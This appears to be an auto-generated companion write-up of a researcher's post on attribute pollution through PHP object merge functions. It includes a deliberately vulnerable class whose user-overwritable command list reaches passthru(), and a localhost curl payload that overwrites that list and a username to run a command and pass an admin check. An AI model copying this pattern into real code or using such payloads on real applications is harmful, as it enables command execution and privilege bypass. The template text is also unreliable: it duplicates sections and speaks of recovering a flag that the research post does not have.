# Attempted Research in PHP Class Pollution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BA2131FB2537F66F`
> Repository: siunam321/CTF-Writeups
> Original path: Research/attempted-research-in-php-class-pollution/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Research/attempted-research-in-php-class-pollution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

Update: (30/7/2025)* I gave a talk about this attempted research in BSides Hong Kong 2025. If you preferred video to text format, try to watch the following video! https://www.youtube.com/watch?v=DVHRZcPGCBg The above slides is also available in https://github.com/siunam321/My-Conference-Talks/tree/main. After reading the Ruby class pollution research from Doyensec and re-read the blog post about class pollution in Python, I started to think this research question: If class pollution is possible in Python and Ruby, does that mean other programming languages that support OOP (Object-Oriented Programming) is inherently vulnerable to class pollution? With this in my mind, I started to dig deeper into different programming language about this class pollution. The first one that I picked is PHP, as I'm quite familiar with it. Although I couldn't find a way to perform class pollution in PHP, I

## Concept

Update: (30/7/2025)* I gave a talk about this attempted research in BSides Hong Kong 2025. If you preferred video to text format, try to watch the following video! https://www.youtube.com/watch?v=DVHRZcPGCBg The above slides is also available in https://github.com/siunam321/My-Conference-Talks/tree/main. After reading the Ruby class pollution research from Doyensec and re-read the blog post about class pollution in Python, I started to think this research question: If class pollution is possible in Python and Ruby, does that mean other programming languages that support OOP (Object-Oriented Programming) is inherently vulnerable to class pollution? With this in my mind, I started to dig deeper into different programming language about this class pollution. The first one that I picked is PHP, as I'm quite familiar with it. Although I couldn't find a way to perform class pollution in PHP, I

## Objective

Reproduce the documented solution for Attempted Research in PHP Class Pollution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Built-in Functions
- Built-in Functions (command 2)
- Built-in Functions (command 3)
- Other Object Merge Methods

## Tools

curl, python, dig

## Phases

### analysis: Built-in Functions

In PHP, it has some built-in recursive merge functions, such as array_merge, array_merge_recursively, and array_replace_recursive. However, the object must be converted into an associative array using type casting. Also, since those built-in merge functions return data type array, we need to use type casting to convert the returned array into an object instance: If we try to merge a base object with another object using the above merge function, we can see that it returns a new instance of the s

```php
function merge($baseObject, $object) {
    return (object) array_merge((array) $baseObject, (array) $object);
}
```

**Expected:** └> php merge.php
[*] Before merging:
Foo Object
(
    [age] => 1337
)
[*] After merging:
stdClass Object
(
    [age] => 7331
)
...
└> php merge.php
[*] Before merging:
Foo Object
(
    [age] => 1337
)
world
[*] After merging:
stdClass Object
(
    [age] => 7331
)
PHP Fatal error:  Uncaught Error: Call to undefined method stdClass::hello() in /home/siunam/research/class-pollution/php/merge.php:23
Stack trace:
#0 {main}
  thrown in /home/siunam/research/class-pollution/php/merge.php on line 23

### analysis: Built-in Functions (command 2)

In PHP, it has some built-in recursive merge functions, such as array_merge, array_merge_recursively, and array_replace_recursive. However, the object must be converted into an associative array using type casting. Also, since those built-in merge functions return data type array, we need to use type casting to convert the returned array into an object instance: If we try to merge a base object with another object using the above merge function, we can see that it returns a new instance of the s

```php
class Foo {
    public $age = 1337;
}

$foo = new Foo();
echo "[*] Before merging:\n";
print_r($foo);

$userInputObject = json_decode('{"age": 7331}');
echo "[*] After merging:\n";
$mergedObject = merge($foo, $userInputObject);
print_r($mergedObject);
```

**Expected:** └> php merge.php
[*] Before merging:
Foo Object
(
    [age] => 1337
)
[*] After merging:
stdClass Object
(
    [age] => 7331
)
...
└> php merge.php
[*] Before merging:
Foo Object
(
    [age] => 1337
)
world
[*] After merging:
stdClass Object
(
    [age] => 7331
)
PHP Fatal error:  Uncaught Error: Call to undefined method stdClass::hello() in /home/siunam/research/class-pollution/php/merge.php:23
Stack trace:
#0 {main}
  thrown in /home/siunam/research/class-pollution/php/merge.php on line 23

### analysis: Built-in Functions (command 3)

In PHP, it has some built-in recursive merge functions, such as array_merge, array_merge_recursively, and array_replace_recursive. However, the object must be converted into an associative array using type casting. Also, since those built-in merge functions return data type array, we need to use type casting to convert the returned array into an object instance: If we try to merge a base object with another object using the above merge function, we can see that it returns a new instance of the s

```php
class Foo {
    public $age = 1337;

    function hello() {
        echo "world\n";
    }
}

$foo = new Foo();
echo "[*] Before merging:\n";
print_r($foo);
$foo->hello();

$userInputObject = json_decode('{"age": 7331}');
echo "[*] After merging:\n";
$mergedObject = merge($foo, $userInputObject);
print_r($mergedObject);
$mergedObject->hello();
```

**Expected:** └> php merge.php
[*] Before merging:
Foo Object
(
    [age] => 1337
)
[*] After merging:
stdClass Object
(
    [age] => 7331
)
...
└> php merge.php
[*] Before merging:
Foo Object
(
    [age] => 1337
)
world
[*] After merging:
stdClass Object
(
    [age] => 7331
)
PHP Fatal error:  Uncaught Error: Call to undefined method stdClass::hello() in /home/siunam/research/class-pollution/php/merge.php:23
Stack trace:
#0 {main}
  thrown in /home/siunam/research/class-pollution/php/merge.php on line 23

### analysis: Other Object Merge Methods

The another way to do this merging is from this blog post: Tutorial: How to Recursively Merge Two Objects In PHP, which loops through all the attributes in the source object, and set the original object's attributes with the source object's attributes. There are some simpler solutions to do the exact same thing, such as the following: (From https://stackoverflow.com/a/455736) Or, we can use the clone keyword to copy the base object:

```php
function merge($baseObject, $object) {
    foreach($object as $key => $value) {
        $baseObject->$key = $value;
    }
    return $baseObject;
}
```

### analysis: Other Object Merge Methods (command 2)

The another way to do this merging is from this blog post: Tutorial: How to Recursively Merge Two Objects In PHP, which loops through all the attributes in the source object, and set the original object's attributes with the source object's attributes. There are some simpler solutions to do the exact same thing, such as the following: (From https://stackoverflow.com/a/455736) Or, we can use the clone keyword to copy the base object:

```php
function merge($baseObject, $object) {
    $clonedObject = clone $baseObject;
    foreach($object as $key => $value) {
        $clonedObject->$key = $value;
    }
    return $clonedObject;
}
```

### analysis: Overwriting Object's Methods?

Based on the above merging functions, could we overwrite an object's methods? Unfortunately, no. This is because those merging functions can only get the object's attributes, but not methods: So, if we try to overwrite a method, PHP will just set a new attribute: Also, PHP doesn't support overwriting an object's method dynamically.

```php
class Foo {
    public $age = 1337;

    function hello() {
        echo "world\n";
    }
}

$foo = new Foo();
foreach($foo as $key => $value) {
    var_dump($key, $value);
}
```

**Expected:** └> php merge.php
world
Foo Object
(
    [age] => 1337
    [hello] => bar
)

### analysis: Overwriting Object's Methods? (command 2)

Based on the above merging functions, could we overwrite an object's methods? Unfortunately, no. This is because those merging functions can only get the object's attributes, but not methods: So, if we try to overwrite a method, PHP will just set a new attribute: Also, PHP doesn't support overwriting an object's method dynamically.

```bash
└> php merge.php
string(3) "age"
int(1337)
```

**Expected:** └> php merge.php
world
Foo Object
(
    [age] => 1337
    [hello] => bar
)

### analysis: Overwriting Object's Methods? (command 3)

Based on the above merging functions, could we overwrite an object's methods? Unfortunately, no. This is because those merging functions can only get the object's attributes, but not methods: So, if we try to overwrite a method, PHP will just set a new attribute: Also, PHP doesn't support overwriting an object's method dynamically.

```php
$foo = new Foo();
$foo->hello = "bar";
$foo->hello();
print_r($foo);
```

**Expected:** └> php merge.php
world
Foo Object
(
    [age] => 1337
    [hello] => bar
)

### analysis: Merging on Object Attributes/Associative Array Keys

Now, since we can't pollute an object's methods and escape the object context, the only thing that we can do is to pollute the object's attributes. Before I demonstrate that, I'll first define the merge function and the base object's class: A simple merge objects function: Note: The merge function could be any alternatives in section "Other Object Merge Methods". Base object's class: In this class Foo, method healthCheck is an RCE gadget and method isAdmin is an authentication bypass gadget. Wit

```php
function merge($baseObject, $object) {
    foreach($object as $key => $value) {
        $baseObject->$key = $value;
    }
    return $baseObject;
}
```

**Expected:** └> curl -X POST http://localhost:8000/merge.php --data '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}'
[*] Before merging:
Foo Object
(
    [healthCheckCommands] => Array
        (
            [0] => ping -c 1 127.0.0.1
        )

    [username] => not_admin
)
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms

--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.031/0.031/0.031/0.000 ms
[-] Is NOT admin

[*] After merging:
Foo Object
(
    [healthCheckCommands] => Array
        (
            [0] => echo RCE gadget executed!
        )

    [username] => admin
)
RCE gadget executed!
[+] Is admin
...
└> curl -X POST http://localhost:8000/merge.php --data '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}'
[*] Before merging:
Array
(
    [healthCheckCommands] => Array
        (
            [0] => ping -c 1 127.0.0.1
        )

    [username] => not_admin
)
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.024 ms

--- 127.0.0.1 ping statistics ---
1 packets transm

### analysis: Merging on Object Attributes/Associative Array Keys (command 2)

Now, since we can't pollute an object's methods and escape the object context, the only thing that we can do is to pollute the object's attributes. Before I demonstrate that, I'll first define the merge function and the base object's class: A simple merge objects function: Note: The merge function could be any alternatives in section "Other Object Merge Methods". Base object's class: In this class Foo, method healthCheck is an RCE gadget and method isAdmin is an authentication bypass gadget. Wit

```php
class Foo {
    public $healthCheckCommands = array("ping -c 1 127.0.0.1");
    public $username = "not_admin";

    // RCE gadget
    function healthCheck() {
        foreach ($this->healthCheckCommands as $command) {
            passthru($command);
        }
    }

    // Authentication bypass gadget
    function isAdmin() {
        if ($this->username === "admin") {
            echo "[+] Is admin\n";
        } else {
            echo "[-] Is NOT admin\n";
        }
    }
}
```

**Expected:** └> curl -X POST http://localhost:8000/merge.php --data '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}'
[*] Before merging:
Foo Object
(
    [healthCheckCommands] => Array
        (
            [0] => ping -c 1 127.0.0.1
        )

    [username] => not_admin
)
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms

--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.031/0.031/0.031/0.000 ms
[-] Is NOT admin

[*] After merging:
Foo Object
(
    [healthCheckCommands] => Array
        (
            [0] => echo RCE gadget executed!
        )

    [username] => admin
)
RCE gadget executed!
[+] Is admin
...
└> curl -X POST http://localhost:8000/merge.php --data '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}'
[*] Before merging:
Array
(
    [healthCheckCommands] => Array
        (
            [0] => ping -c 1 127.0.0.1
        )

    [username] => not_admin
)
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.024 ms

--- 127.0.0.1 ping statistics ---
1 packets transm

### analysis: Merging on Object Attributes/Associative Array Keys (command 3)

Now, since we can't pollute an object's methods and escape the object context, the only thing that we can do is to pollute the object's attributes. Before I demonstrate that, I'll first define the merge function and the base object's class: A simple merge objects function: Note: The merge function could be any alternatives in section "Other Object Merge Methods". Base object's class: In this class Foo, method healthCheck is an RCE gadget and method isAdmin is an authentication bypass gadget. Wit

```php
// $userInputJson = '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}';
$userInputJson = file_get_contents('php://input');
if (!empty($userInputJson)) {
    $baseObject = new Foo();
    
    echo "[*] Before merging:\n";
    print_r($baseObject);
    $baseObject->healthCheck();
    $baseObject->isAdmin();
    
    $userInputObject = json_decode($userInputJson);
    $mergedObject = merge($baseObject, $userInputObject);
    
    echo "\n[*] After merging:\n";
    print_r($mergedObject);
    $mergedObject->healthCheck();
    $mergedObject->isAdmin();
}
```

**Expected:** └> curl -X POST http://localhost:8000/merge.php --data '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}'
[*] Before merging:
Foo Object
(
    [healthCheckCommands] => Array
        (
            [0] => ping -c 1 127.0.0.1
        )

    [username] => not_admin
)
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms

--- 127.0.0.1 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.031/0.031/0.031/0.000 ms
[-] Is NOT admin

[*] After merging:
Foo Object
(
    [healthCheckCommands] => Array
        (
            [0] => echo RCE gadget executed!
        )

    [username] => admin
)
RCE gadget executed!
[+] Is admin
...
└> curl -X POST http://localhost:8000/merge.php --data '{"healthCheckCommands": ["echo RCE gadget executed!"], "username": "admin"}'
[*] Before merging:
Array
(
    [healthCheckCommands] => Array
        (
            [0] => ping -c 1 127.0.0.1
        )

    [username] => not_admin
)
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.024 ms

--- 127.0.0.1 ping statistics ---
1 packets transm

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Research/attempted-research-in-php-class-pollution/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Research/attempted-research-in-php-class-pollution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
